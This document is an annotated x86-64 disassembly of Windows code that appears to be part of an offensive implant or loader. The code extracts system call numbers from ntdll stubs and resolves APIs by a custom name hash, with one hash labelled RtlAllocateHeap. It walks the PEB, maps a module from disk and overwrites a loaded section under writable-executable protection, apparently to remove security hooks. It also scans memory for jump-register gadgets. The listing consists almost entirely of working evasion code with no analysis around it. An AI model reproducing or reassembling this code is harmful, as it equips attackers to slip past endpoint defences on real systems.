00000e30: c3                         ret
00000e31: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00000e38: 80 79 01 8b                cmp byte ptr [rcx + 1], 0x8b
00000e3c: 75 f2                      jne 0xe30
00000e3e: 80 79 02 d1                cmp byte ptr [rcx + 2], 0xd1
00000e42: 75 da                      jne 0xe1e
00000e44: 41 80 f8 b8                cmp r8b, 0xb8
00000e48: 75 d4                      jne 0xe1e
00000e4a: 80 79 06 00                cmp byte ptr [rcx + 6], 0
00000e4e: 75 e0                      jne 0xe30
00000e50: 0f b6 41 05                movzx eax, byte ptr [rcx + 5]
00000e54: c1 e0 08                   shl eax, 8
00000e57: 41 89 c0                   mov r8d, eax
00000e5a: 0f b6 41 04                movzx eax, byte ptr [rcx + 4]
00000e5e: 44 09 c0                   or eax, r8d
00000e61: 01 d0                      add eax, edx
00000e63: c3                         ret
00000e64: 90                         nop
00000e65: 90                         nop
00000e66: 90                         nop
00000e67: 90                         nop
00000e68: 90                         nop
00000e69: 90                         nop
00000e6a: 90                         nop
00000e6b: 90                         nop
00000e6c: 90                         nop
00000e6d: 90                         nop
00000e6e: 90                         nop
00000e6f: 90                         nop
00000e70: 48 b8 5c 00 3f 00 3f 00 5c 00 movabs rax, 0x5c003f003f005c   ; UTF-16LE literal "\??\"
00000e7a: 55                         push rbp
00000e7b: 48 89 e5                   mov rbp, rsp
00000e7e: 41 57                      push r15
00000e80: 41 56                      push r14
00000e82: 41 55                      push r13
00000e84: 4d 89 c5                   mov r13, r8
00000e87: 41 54                      push r12
00000e89: 57                         push rdi
00000e8a: 48 89 d7                   mov rdi, rdx
00000e8d: 56                         push rsi
00000e8e: 48 89 ce                   mov rsi, rcx
00000e91: 4c 89 c1                   mov rcx, r8
00000e94: 53                         push rbx
00000e95: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00000e99: 48 81 ec 20 01 00 00       sub rsp, 0x120
00000ea0: 48 89 84 24 b6 00 00 00    mov qword ptr [rsp + 0xb6], rax
00000ea8: 31 c0                      xor eax, eax
00000eaa: 66 89 84 24 be 00 00 00    mov word ptr [rsp + 0xbe], ax
00000eb2: e8 a9 28 00 00             call 0x3760
00000eb7: 31 c9                      xor ecx, ecx
00000eb9: 8d 54 00 0a                lea edx, [rax + rax + 0xa]
00000ebd: 49 89 c4                   mov r12, rax
00000ec0: e8 eb 03 00 00             call 0x12b0
00000ec5: 45 89 e4                   mov r12d, r12d
00000ec8: 48 8d 94 24 b6 00 00 00    lea rdx, [rsp + 0xb6]
00000ed0: 41 b8 08 00 00 00          mov r8d, 8
00000ed6: 48 89 c3                   mov rbx, rax
00000ed9: 48 89 c1                   mov rcx, rax
00000edc: e8 ef 26 00 00             call 0x35d0
00000ee1: 4f 8d 04 24                lea r8, [r12 + r12]
00000ee5: 4c 89 ea                   mov rdx, r13
00000ee8: 48 8d 4b 08                lea rcx, [rbx + 8]
00000eec: e8 df 26 00 00             call 0x35d0
00000ef1: 48 89 d9                   mov rcx, rbx
00000ef4: 48 89 9c 24 c8 00 00 00    mov qword ptr [rsp + 0xc8], rbx
00000efc: 48 c7 84 24 c0 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xc0], 0
00000f08: e8 53 28 00 00             call 0x3760
00000f0d: c7 44 24 30 60 00 00 00    mov dword ptr [rsp + 0x30], 0x60
00000f15: 48 89 f1                   mov rcx, rsi
00000f18: 48 8d 94 24 80 00 00 00    lea rdx, [rsp + 0x80]
00000f20: 01 c0                      add eax, eax
00000f22: c7 44 24 28 01 00 00 00    mov dword ptr [rsp + 0x28], 1
00000f2a: 4c 8d 8c 24 f0 00 00 00    lea r9, [rsp + 0xf0]
00000f32: 41 b8 89 00 12 00          mov r8d, 0x120089
00000f38: 66 89 84 24 c0 00 00 00    mov word ptr [rsp + 0xc0], ax
00000f40: 83 c0 02                   add eax, 2
00000f43: 66 89 84 24 c2 00 00 00    mov word ptr [rsp + 0xc2], ax
00000f4b: 48 8d 84 24 c0 00 00 00    lea rax, [rsp + 0xc0]
00000f53: 48 89 84 24 00 01 00 00    mov qword ptr [rsp + 0x100], rax
00000f5b: 48 8d 84 24 d0 00 00 00    lea rax, [rsp + 0xd0]
00000f63: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
00000f68: 48 c7 84 24 d0 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xd0], 0
00000f74: 48 c7 84 24 d8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xd8], 0
00000f80: c7 84 24 f0 00 00 00 30 00 00 00 mov dword ptr [rsp + 0xf0], 0x30
00000f8b: 48 c7 84 24 f8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xf8], 0
00000f97: c7 84 24 08 01 00 00 40 00 00 00 mov dword ptr [rsp + 0x108], 0x40
00000fa2: 48 c7 84 24 10 01 00 00 00 00 00 00 mov qword ptr [rsp + 0x110], 0
00000fae: 48 c7 84 24 18 01 00 00 00 00 00 00 mov qword ptr [rsp + 0x118], 0
00000fba: 48 c7 84 24 80 00 00 00 00 00 00 00 mov qword ptr [rsp + 0x80], 0
00000fc6: e8 45 2b 00 00             call 0x3b10
00000fcb: 85 c0                      test eax, eax
00000fcd: 74 11                      je 0xfe0
00000fcf: 48 8d 65 c8                lea rsp, [rbp - 0x38]
00000fd3: 5b                         pop rbx
00000fd4: 5e                         pop rsi
00000fd5: 5f                         pop rdi
00000fd6: 41 5c                      pop r12
00000fd8: 41 5d                      pop r13
00000fda: 41 5e                      pop r14
00000fdc: 41 5f                      pop r15
00000fde: 5d                         pop rbp
00000fdf: c3                         ret
00000fe0: 4c 63 6f 3c                movsxd r13, dword ptr [rdi + 0x3c]
00000fe4: 31 c9                      xor ecx, ecx
00000fe6: 48 c7 84 24 e0 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xe0], 0
00000ff2: 48 c7 84 24 e8 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xe8], 0
00000ffe: 48 c7 84 24 88 00 00 00 00 00 00 00 mov qword ptr [rsp + 0x88], 0
0000100a: 49 01 fd                   add r13, rdi
0000100d: 45 8b 75 50                mov r14d, dword ptr [r13 + 0x50]
00001011: 44 89 f2                   mov edx, r14d
00001014: e8 97 02 00 00             call 0x12b0
00001019: 44 89 74 24 38             mov dword ptr [rsp + 0x38], r14d
0000101e: 45 31 c9                   xor r9d, r9d
00001021: 45 31 c0                   xor r8d, r8d
00001024: 49 89 c4                   mov r12, rax
00001027: 48 8d 84 24 88 00 00 00    lea rax, [rsp + 0x88]
0000102f: 48 89 f1                   mov rcx, rsi
00001032: 48 c7 44 24 48 00 00 00 00 mov qword ptr [rsp + 0x48], 0
0000103b: 48 89 44 24 40             mov qword ptr [rsp + 0x40], rax
00001040: 48 8d 84 24 e0 00 00 00    lea rax, [rsp + 0xe0]
00001048: 48 8b 94 24 80 00 00 00    mov rdx, qword ptr [rsp + 0x80]
00001050: 4c 89 64 24 30             mov qword ptr [rsp + 0x30], r12
00001055: 48 89 44 24 28             mov qword ptr [rsp + 0x28], rax
0000105a: 48 c7 44 24 20 00 00 00 00 mov qword ptr [rsp + 0x20], 0
00001063: e8 08 2d 00 00             call 0x3d70
00001068: 85 c0                      test eax, eax
0000106a: 0f 85 5f ff ff ff          jne 0xfcf
00001070: 41 0f b7 45 14             movzx eax, word ptr [r13 + 0x14]
00001075: 4d 63 54 24 3c             movsxd r10, dword ptr [r12 + 0x3c]
0000107a: 4c 8d b4 24 90 00 00 00    lea r14, [rsp + 0x90]
00001082: 4c 8d 8c 24 98 00 00 00    lea r9, [rsp + 0x98]
0000108a: 4d 89 f0                   mov r8, r14
0000108d: c7 44 24 7c 00 00 00 00    mov dword ptr [rsp + 0x7c], 0
00001095: 49 8d 54 05 18             lea rdx, [r13 + rax + 0x18]
0000109a: 4f 8d 3c 22                lea r15, [r10 + r12]
0000109e: 4c 89 4c 24 50             mov qword ptr [rsp + 0x50], r9
000010a3: 8b 42 0c                   mov eax, dword ptr [rdx + 0xc]
000010a6: 48 01 f8                   add rax, rdi
000010a9: 48 89 84 24 90 00 00 00    mov qword ptr [rsp + 0x90], rax
000010b1: 8b 42 08                   mov eax, dword ptr [rdx + 8]
000010b4: 48 c7 c2 ff ff ff ff       mov rdx, 0xffffffffffffffff
000010bb: 48 89 84 24 98 00 00 00    mov qword ptr [rsp + 0x98], rax
000010c3: 41 0f b7 47 14             movzx eax, word ptr [r15 + 0x14]
000010c8: 49 8d 44 07 18             lea rax, [r15 + rax + 0x18]
000010cd: 8b 48 14                   mov ecx, dword ptr [rax + 0x14]
000010d0: 8b 40 10                   mov eax, dword ptr [rax + 0x10]
000010d3: c7 44 24 20 40 00 00 00    mov dword ptr [rsp + 0x20], 0x40
000010db: 89 44 24 5c                mov dword ptr [rsp + 0x5c], eax
000010df: 48 8d 44 24 7c             lea rax, [rsp + 0x7c]
000010e4: 48 89 44 24 28             mov qword ptr [rsp + 0x28], rax
000010e9: 89 4c 24 60                mov dword ptr [rsp + 0x60], ecx
000010ed: 48 89 f1                   mov rcx, rsi
000010f0: 48 89 44 24 68             mov qword ptr [rsp + 0x68], rax
000010f5: e8 16 2b 00 00             call 0x3c10
000010fa: 85 c0                      test eax, eax
000010fc: 0f 85 cd fe ff ff          jne 0xfcf
00001102: 8b 54 24 60                mov edx, dword ptr [rsp + 0x60]
00001106: 44 8b 44 24 5c             mov r8d, dword ptr [rsp + 0x5c]
0000110b: 48 8b 8c 24 90 00 00 00    mov rcx, qword ptr [rsp + 0x90]
00001113: 4c 01 e2                   add rdx, r12
00001116: e8 b5 24 00 00             call 0x35d0
0000111b: 48 8b 44 24 68             mov rax, qword ptr [rsp + 0x68]
00001120: 4d 89 f0                   mov r8, r14
00001123: 48 89 f1                   mov rcx, rsi
00001126: 4c 8b 4c 24 50             mov r9, qword ptr [rsp + 0x50]
0000112b: 48 c7 c2 ff ff ff ff       mov rdx, 0xffffffffffffffff
00001132: 48 89 44 24 28             mov qword ptr [rsp + 0x28], rax
00001137: 8b 44 24 7c                mov eax, dword ptr [rsp + 0x7c]
0000113b: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
0000113f: e8 cc 2a 00 00             call 0x3c10
00001144: 85 c0                      test eax, eax
00001146: 0f 85 83 fe ff ff          jne 0xfcf
0000114c: 41 8b 85 88 00 00 00       mov eax, dword ptr [r13 + 0x88]
00001153: 41 8b 8f 88 00 00 00       mov ecx, dword ptr [r15 + 0x88]
0000115a: 4c 89 e2                   mov rdx, r12
0000115d: 4c 8d 14 38                lea r10, [rax + rdi]
00001161: 41 8b bd 8c 00 00 00       mov edi, dword ptr [r13 + 0x8c]
00001168: 4c 8d ac 24 a0 00 00 00    lea r13, [rsp + 0xa0]
00001170: 4c 89 94 24 a0 00 00 00    mov qword ptr [rsp + 0xa0], r10
00001178: 4c 89 54 24 60             mov qword ptr [rsp + 0x60], r10
0000117d: 48 89 bc 24 a8 00 00 00    mov qword ptr [rsp + 0xa8], rdi
00001185: e8 a6 f1 ff ff             call 0x330
0000118a: 4c 8b 7c 24 68             mov r15, qword ptr [rsp + 0x68]
0000118f: 4d 89 e8                   mov r8, r13
00001192: 48 89 f1                   mov rcx, rsi
00001195: c7 44 24 20 04 00 00 00    mov dword ptr [rsp + 0x20], 4
0000119d: 4c 8d 8c 24 a8 00 00 00    lea r9, [rsp + 0xa8]
000011a5: 41 89 c6                   mov r14d, eax
000011a8: 48 c7 c2 ff ff ff ff       mov rdx, 0xffffffffffffffff
000011af: 4c 89 7c 24 28             mov qword ptr [rsp + 0x28], r15
000011b4: c7 44 24 7c 00 00 00 00    mov dword ptr [rsp + 0x7c], 0
000011bc: 4c 89 4c 24 68             mov qword ptr [rsp + 0x68], r9
000011c1: e8 4a 2a 00 00             call 0x3c10
000011c6: 85 c0                      test eax, eax
000011c8: 0f 85 01 fe ff ff          jne 0xfcf
000011ce: 4c 8b 54 24 60             mov r10, qword ptr [rsp + 0x60]
000011d3: 44 89 f2                   mov edx, r14d
000011d6: 49 89 f8                   mov r8, rdi
000011d9: 4c 01 e2                   add rdx, r12
000011dc: 4c 89 d1                   mov rcx, r10
000011df: e8 ec 23 00 00             call 0x35d0
000011e4: 8b 44 24 7c                mov eax, dword ptr [rsp + 0x7c]
000011e8: 4d 89 e8                   mov r8, r13
000011eb: 48 89 f1                   mov rcx, rsi
000011ee: 4c 89 7c 24 28             mov qword ptr [rsp + 0x28], r15
000011f3: 4c 8b 4c 24 68             mov r9, qword ptr [rsp + 0x68]
000011f8: 48 c7 c2 ff ff ff ff       mov rdx, 0xffffffffffffffff
000011ff: 89 44 24 20                mov dword ptr [rsp + 0x20], eax
00001203: e8 08 2a 00 00             call 0x3c10
00001208: 85 c0                      test eax, eax
0000120a: 0f 85 bf fd ff ff          jne 0xfcf
00001210: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00001219: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
0000121d: 4d 89 e0                   mov r8, r12
00001220: 31 d2                      xor edx, edx
00001222: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00001226: ff 96 20 01 00 00          call qword ptr [rsi + 0x120]
0000122c: 49 89 d8                   mov r8, rbx
0000122f: 31 d2                      xor edx, edx
00001231: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
0000123a: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
0000123e: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
00001242: ff 96 20 01 00 00          call qword ptr [rsi + 0x120]
00001248: e9 82 fd ff ff             jmp 0xfcf
0000124d: 90                         nop
0000124e: 90                         nop
0000124f: 90                         nop
; --- custom 32-bit API-name hash (case-sensitive export name) ---
00001250: 0f b6 01                   movzx eax, byte ptr [rcx]
00001253: 84 c0                      test al, al
00001255: 74 49                      je 0x12a0
00001257: 41 b8 10 00 00 00          mov r8d, 0x10
0000125d: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00001260: 0f be d0                   movsx edx, al
00001263: 48 83 c1 01                add rcx, 1
00001267: 42 8d 04 02                lea eax, [rdx + r8]
0000126b: 89 c2                      mov edx, eax
0000126d: c1 ea 08                   shr edx, 8
00001270: 01 d0                      add eax, edx
00001272: 41 89 c0                   mov r8d, eax
00001275: 41 c1 e0 07                shl r8d, 7
00001279: 41 31 c0                   xor r8d, eax
0000127c: 0f b6 01                   movzx eax, byte ptr [rcx]
0000127f: 84 c0                      test al, al
00001281: 75 dd                      jne 0x1260
00001283: 44 89 c0                   mov eax, r8d
00001286: 83 f0 09                   xor eax, 9
00001289: 41 01 c0                   add r8d, eax
0000128c: 44 89 c0                   mov eax, r8d
0000128f: c1 e0 0d                   shl eax, 0xd
00001292: 44 31 c0                   xor eax, r8d
00001295: 41 89 c0                   mov r8d, eax
00001298: 41 c1 e8 13                shr r8d, 0x13
0000129c: 44 01 c0                   add eax, r8d
0000129f: c3                         ret
000012a0: b8 29 20 05 00             mov eax, 0x52029
000012a5: c3                         ret
000012a6: 90                         nop
000012a7: 90                         nop
000012a8: 90                         nop
000012a9: 90                         nop
000012aa: 90                         nop
000012ab: 90                         nop
000012ac: 90                         nop
000012ad: 90                         nop
000012ae: 90                         nop
000012af: 90                         nop
000012b0: 41 55                      push r13
000012b2: 41 54                      push r12
000012b4: 45 31 e4                   xor r12d, r12d
000012b7: 53                         push rbx
000012b8: 48 83 ec 20                sub rsp, 0x20
000012bc: 85 d2                      test edx, edx
000012be: 74 4b                      je 0x130b
000012c0: 89 d3                      mov ebx, edx
000012c2: 49 89 cd                   mov r13, rcx
000012c5: e8 66 f6 ff ff             call 0x930
000012ca: ba 97 ed 11 d8             mov edx, 0xd811ed97   ; API hash 0xd811ed97 -> RtlAllocateHeap
000012cf: 31 c9                      xor ecx, ecx
000012d1: 49 89 c0                   mov r8, rax
000012d4: e8 37 f3 ff ff             call 0x610
000012d9: 44 8d 43 01                lea r8d, [rbx + 1]
000012dd: 65 48 8b 14 25 30 00 00 00 mov rdx, qword ptr gs:[0x30]
000012e6: 48 8b 52 60                mov rdx, qword ptr [rdx + 0x60]
000012ea: 48 8b 4a 30                mov rcx, qword ptr [rdx + 0x30]
000012ee: ba 08 00 00 00             mov edx, 8
000012f3: ff d0                      call rax
000012f5: 49 89 c4                   mov r12, rax
000012f8: 4d 85 ed                   test r13, r13
000012fb: 74 0e                      je 0x130b
000012fd: 41 89 d8                   mov r8d, ebx
00001300: 4c 89 ea                   mov rdx, r13
00001303: 48 89 c1                   mov rcx, rax
00001306: e8 c5 22 00 00             call 0x35d0
0000130b: 48 83 c4 20                add rsp, 0x20
0000130f: 4c 89 e0                   mov rax, r12
00001312: 5b                         pop rbx
00001313: 41 5c                      pop r12
00001315: 41 5d                      pop r13
00001317: c3                         ret
00001318: 90                         nop
00001319: 90                         nop
0000131a: 90                         nop
0000131b: 90                         nop
0000131c: 90                         nop
0000131d: 90                         nop
0000131e: 90                         nop
0000131f: 90                         nop
00001320: 48 83 ec 28                sub rsp, 0x28
00001324: 48 85 c9                   test rcx, rcx
00001327: 74 67                      je 0x1390
00001329: e8 52 24 00 00             call 0x3780
0000132e: 01 c0                      add eax, eax
00001330: 83 e8 01                   sub eax, 1
00001333: 41 b8 10 00 00 00          mov r8d, 0x10
00001339: 4c 8d 4c 01 01             lea r9, [rcx + rax + 1]
0000133e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00001340: 0f b6 01                   movzx eax, byte ptr [rcx]
00001343: 3c 60                      cmp al, 0x60
00001345: 8d 50 e0                   lea edx, [rax - 0x20]
00001348: 0f 47 c2                   cmova eax, edx
0000134b: 48 83 c1 01                add rcx, 1
0000134f: 0f b6 d0                   movzx edx, al
00001352: 42 8d 04 02                lea eax, [rdx + r8]
00001356: 89 c2                      mov edx, eax
00001358: c1 ea 08                   shr edx, 8
0000135b: 01 d0                      add eax, edx
0000135d: 41 89 c0                   mov r8d, eax
00001360: 41 c1 e0 07                shl r8d, 7
00001364: 41 31 c0                   xor r8d, eax
00001367: 4c 39 c9                   cmp rcx, r9
0000136a: 75 d4                      jne 0x1340
0000136c: 44 89 c0                   mov eax, r8d
0000136f: 48 83 c4 28                add rsp, 0x28
00001373: 83 f0 09                   xor eax, 9
00001376: 44 01 c0                   add eax, r8d
00001379: 41 89 c0                   mov r8d, eax
0000137c: 41 c1 e0 0d                shl r8d, 0xd
00001380: 44 31 c0                   xor eax, r8d
00001383: 41 89 c0                   mov r8d, eax
00001386: 41 c1 e8 13                shr r8d, 0x13
0000138a: 44 01 c0                   add eax, r8d
0000138d: c3                         ret
0000138e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00001390: 31 c0                      xor eax, eax
00001392: eb 9c                      jmp 0x1330
00001394: 90                         nop
00001395: 90                         nop
00001396: 90                         nop
00001397: 90                         nop
00001398: 90                         nop
00001399: 90                         nop
0000139a: 90                         nop
0000139b: 90                         nop
0000139c: 90                         nop
0000139d: 90                         nop
0000139e: 90                         nop
0000139f: 90                         nop
000013a0: 44 0f be c2                movsx r8d, dl
000013a4: 0f b6 c1                   movzx eax, cl
000013a7: 44 89 c1                   mov ecx, r8d
000013aa: 41 89 c1                   mov r9d, eax
000013ad: f7 d9                      neg ecx
000013af: 41 d3 e1                   shl r9d, cl
000013b2: 44 89 c1                   mov ecx, r8d
000013b5: d3 f8                      sar eax, cl
000013b7: 84 d2                      test dl, dl
000013b9: 41 0f 4e c1                cmovle eax, r9d
000013bd: c3                         ret
000013be: 90                         nop
000013bf: 90                         nop
000013c0: 55                         push rbp
000013c1: 48 89 e5                   mov rbp, rsp
000013c4: 41 57                      push r15
000013c6: 41 56                      push r14
000013c8: 41 55                      push r13
000013ca: 41 54                      push r12
000013cc: 57                         push rdi
000013cd: 56                         push rsi
000013ce: 53                         push rbx
000013cf: 48 89 cb                   mov rbx, rcx
000013d2: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
000013d6: 48 81 ec e0 00 00 00       sub rsp, 0xe0
000013dd: 48 8b 4a 08                mov rcx, qword ptr [rdx + 8]
000013e1: 48 89 55 18                mov qword ptr [rbp + 0x18], rdx
000013e5: 4c 89 45 20                mov qword ptr [rbp + 0x20], r8
000013e9: 83 f9 09                   cmp ecx, 9
000013ec: 7f 33                      jg 0x1421
000013ee: ba 09 00 00 00             mov edx, 9
000013f3: 4c 63 c1                   movsxd r8, ecx
000013f6: 48 8b 45 18                mov rax, qword ptr [rbp + 0x18]
000013fa: 48 8b 7d 18                mov rdi, qword ptr [rbp + 0x18]
000013fe: 29 ca                      sub edx, ecx
00001400: 4c 01 c2                   add rdx, r8
00001403: 4a 8d 04 c0                lea rax, [rax + r8*8]
00001407: 48 8d 54 d7 08             lea rdx, [rdi + rdx*8 + 8]
0000140c: 0f 1f 40 00                nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00001410: 48 c7 40 10 00 00 00 00    mov qword ptr [rax + 0x10], 0
00001418: 48 83 c0 08                add rax, 8
0000141c: 48 39 c2                   cmp rdx, rax
0000141f: 75 ef                      jne 0x1410
00001421: 48 8b 45 20                mov rax, qword ptr [rbp + 0x20]
00001425: 48 83 bb 68 01 00 00 00    cmp qword ptr [rbx + 0x168], 0
0000142d: c7 00 00 00 00 00          mov dword ptr [rax], 0
00001433: 0f 84 af 03 00 00          je 0x17e8
00001439: 48 83 bb 70 01 00 00 00    cmp qword ptr [rbx + 0x170], 0
00001441: 0f 84 d9 03 00 00          je 0x1820
00001447: 48 83 bb b0 01 00 00 00    cmp qword ptr [rbx + 0x1b0], 0
0000144f: 4c 8d a3 c8 01 00 00       lea r12, [rbx + 0x1c8]
00001456: 0f 84 dc 02 00 00          je 0x1738
0000145c: 48 8b 93 68 01 00 00       mov rdx, qword ptr [rbx + 0x168]
00001463: be 08 00 00 00             mov esi, 8
00001468: 48 85 d2                   test rdx, rdx
0000146b: 74 0e                      je 0x147b
0000146d: 48 89 d9                   mov rcx, rbx
00001470: e8 fb f6 ff ff             call 0xb70
00001475: 89 c6                      mov esi, eax
00001477: 48 83 c6 08                add rsi, 8
0000147b: 48 8b 93 70 01 00 00       mov rdx, qword ptr [rbx + 0x170]
00001482: bf 08 00 00 00             mov edi, 8
00001487: 48 85 d2                   test rdx, rdx
0000148a: 74 0e                      je 0x149a
0000148c: 48 89 d9                   mov rcx, rbx
0000148f: e8 dc f6 ff ff             call 0xb70
00001494: 89 c7                      mov edi, eax
00001496: 48 83 c7 08                add rdi, 8
0000149a: 48 8b 93 c8 01 00 00       mov rdx, qword ptr [rbx + 0x1c8]
000014a1: 41 bf 08 00 00 00          mov r15d, 8
000014a7: 48 85 d2                   test rdx, rdx
000014aa: 74 0e                      je 0x14ba
000014ac: 48 89 d9                   mov rcx, rbx
000014af: e8 bc f6 ff ff             call 0xb70
000014b4: 89 c1                      mov ecx, eax
000014b6: 4c 8d 79 08                lea r15, [rcx + 8]
000014ba: 48 01 fe                   add rsi, rdi
000014bd: 31 c9                      xor ecx, ecx
000014bf: 4c 8d 74 24 48             lea r14, [rsp + 0x48]
000014c4: 4a 8d 04 3e                lea rax, [rsi + r15]
000014c8: 48 8d 74 24 58             lea rsi, [rsp + 0x58]
000014cd: 89 c2                      mov edx, eax
000014cf: 48 89 44 24 30             mov qword ptr [rsp + 0x30], rax
000014d4: e8 d7 fd ff ff             call 0x12b0
000014d9: 41 b8 08 00 00 00          mov r8d, 8
000014df: 4c 89 e2                   mov rdx, r12
000014e2: 49 89 c5                   mov r13, rax
000014e5: 48 89 c1                   mov rcx, rax
000014e8: e8 e3 20 00 00             call 0x35d0
000014ed: 4b 8d 4c 3d 00             lea rcx, [r13 + r15]
000014f2: 48 8d 93 70 01 00 00       lea rdx, [rbx + 0x170]
000014f9: 41 b8 08 00 00 00          mov r8d, 8
000014ff: e8 cc 20 00 00             call 0x35d0
00001504: 4a 8d 0c 3f                lea rcx, [rdi + r15]
00001508: 4c 8d 7c 24 60             lea r15, [rsp + 0x60]
0000150d: 41 b8 08 00 00 00          mov r8d, 8
00001513: 48 8d 93 68 01 00 00       lea rdx, [rbx + 0x168]
0000151a: 4c 01 e9                   add rcx, r13
0000151d: e8 ae 20 00 00             call 0x35d0
00001522: b8 02 ff ff ff             mov eax, 0xffffff02
00001527: ba 02 ff ff ff             mov edx, 0xffffff02
0000152c: b9 02 ff ff ff             mov ecx, 0xffffff02
00001531: 66 89 44 24 48             mov word ptr [rsp + 0x48], ax
00001536: 48 8d 44 24 4b             lea rax, [rsp + 0x4b]
0000153b: 41 b8 02 ff ff ff          mov r8d, 0xffffff02
00001541: 49 89 f1                   mov r9, rsi
00001544: 48 89 84 24 88 00 00 00    mov qword ptr [rsp + 0x88], rax
0000154c: 48 8d 44 24 4e             lea rax, [rsp + 0x4e]
00001551: 48 8b bb e8 00 00 00       mov rdi, qword ptr [rbx + 0xe8]
00001558: 48 89 84 24 90 00 00 00    mov qword ptr [rsp + 0x90], rax
00001560: 48 8d 44 24 51             lea rax, [rsp + 0x51]
00001565: 48 89 84 24 98 00 00 00    mov qword ptr [rsp + 0x98], rax
0000156d: 48 8d 44 24 54             lea rax, [rsp + 0x54]
00001572: 48 89 84 24 a0 00 00 00    mov qword ptr [rsp + 0xa0], rax
0000157a: 48 8b 83 e0 00 00 00       mov rax, qword ptr [rbx + 0xe0]
00001581: c6 44 24 4a e3             mov byte ptr [rsp + 0x4a], 0xe3
00001586: 48 89 44 24 68             mov qword ptr [rsp + 0x68], rax
0000158b: 48 8b 83 d8 00 00 00       mov rax, qword ptr [rbx + 0xd8]
00001592: 66 89 54 24 4b             mov word ptr [rsp + 0x4b], dx
00001597: 48 89 44 24 70             mov qword ptr [rsp + 0x70], rax
0000159c: 48 8d 44 24 78             lea rax, [rsp + 0x78]
000015a1: c6 44 24 4d e5             mov byte ptr [rsp + 0x4d], 0xe5
000015a6: 66 89 4c 24 4e             mov word ptr [rsp + 0x4e], cx
000015ab: c6 44 24 50 e7             mov byte ptr [rsp + 0x50], 0xe7
000015b0: c6 44 24 53 e6             mov byte ptr [rsp + 0x53], 0xe6
000015b5: c7 44 24 54 03 41 ff e4    mov dword ptr [rsp + 0x54], 0xe4ff4103
000015bd: 48 c7 44 24 58 00 00 00 00 mov qword ptr [rsp + 0x58], 0
000015c6: 48 89 44 24 38             mov qword ptr [rsp + 0x38], rax
000015cb: 66 44 89 44 24 51          mov word ptr [rsp + 0x51], r8w
000015d1: 41 b8 02 00 00 00          mov r8d, 2
000015d7: 31 f6                      xor esi, esi
000015d9: 4c 89 f0                   mov rax, r14
000015dc: 48 8d 50 01                lea rdx, [rax + 1]
000015e0: 48 89 f9                   mov rcx, rdi
000015e3: 4c 63 e6                   movsxd r12, esi
000015e6: e8 55 f1 ff ff             call 0x740
000015eb: 48 8b 54 24 58             mov rdx, qword ptr [rsp + 0x58]
000015f0: 48 85 d2                   test rdx, rdx
000015f3: 75 7b                      jne 0x1670
000015f5: 48 83 c6 01                add rsi, 1
000015f9: 48 83 fe 05                cmp rsi, 5
000015fd: 74 11                      je 0x1610
000015ff: 48 8b 84 f4 80 00 00 00    mov rax, qword ptr [rsp + rsi*8 + 0x80]
00001607: 44 0f b6 00                movzx r8d, byte ptr [rax]
0000160b: eb cf                      jmp 0x15dc
0000160d: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00001610: 49 83 c7 08                add r15, 8
00001614: 4c 39 7c 24 38             cmp qword ptr [rsp + 0x38], r15
00001619: 74 15                      je 0x1630
0000161b: 49 8b 3f                   mov rdi, qword ptr [r15]
0000161e: 44 0f b6 44 24 48          movzx r8d, byte ptr [rsp + 0x48]
00001624: eb b1                      jmp 0x15d7
00001626: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
00001630: 45 31 e4                   xor r12d, r12d
00001633: 4d 85 ed                   test r13, r13
00001636: 74 1c                      je 0x1654
00001638: 65 48 8b 04 25 30 00 00 00 mov rax, qword ptr gs:[0x30]
00001641: 48 8b 40 60                mov rax, qword ptr [rax + 0x60]
00001645: 4d 89 e8                   mov r8, r13
00001648: 31 d2                      xor edx, edx
0000164a: 48 8b 48 30                mov rcx, qword ptr [rax + 0x30]
0000164e: ff 93 20 01 00 00          call qword ptr [rbx + 0x120]
00001654: 48 8d 65 c8                lea rsp, [rbp - 0x38]
00001658: 4c 89 e0                   mov rax, r12
0000165b: 5b                         pop rbx
0000165c: 5e                         pop rsi
0000165d: 5f                         pop rdi
0000165e: 41 5c                      pop r12
00001660: 41 5d                      pop r13
00001662: 41 5e                      pop r14
00001664: 41 5f                      pop r15
00001666: 5d                         pop rbp
00001667: c3                         ret
00001668: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001670: 48 8b 45 20                mov rax, qword ptr [rbp + 0x20]
00001674: 48 89 d9                   mov rcx, rbx
00001677: 4c 89 ce                   mov rsi, r9
0000167a: c7 00 01 00 00 00          mov dword ptr [rax], 1
00001680: e8 eb f4 ff ff             call 0xb70
00001685: 4c 8b 74 24 30             mov r14, qword ptr [rsp + 0x30]
0000168a: 31 c9                      xor ecx, ecx
0000168c: 4c 89 a4 24 c0 00 00 00    mov qword ptr [rsp + 0xc0], r12
00001694: 89 c7                      mov edi, eax
00001696: 4c 89 a4 24 b8 00 00 00    mov qword ptr [rsp + 0xb8], r12
0000169e: 49 8d 54 3e 08             lea rdx, [r14 + rdi + 8]
000016a3: 48 c7 84 24 b0 00 00 00 00 00 00 00 mov qword ptr [rsp + 0xb0], 0
000016af: 48 89 94 24 d0 00 00 00    mov qword ptr [rsp + 0xd0], rdx
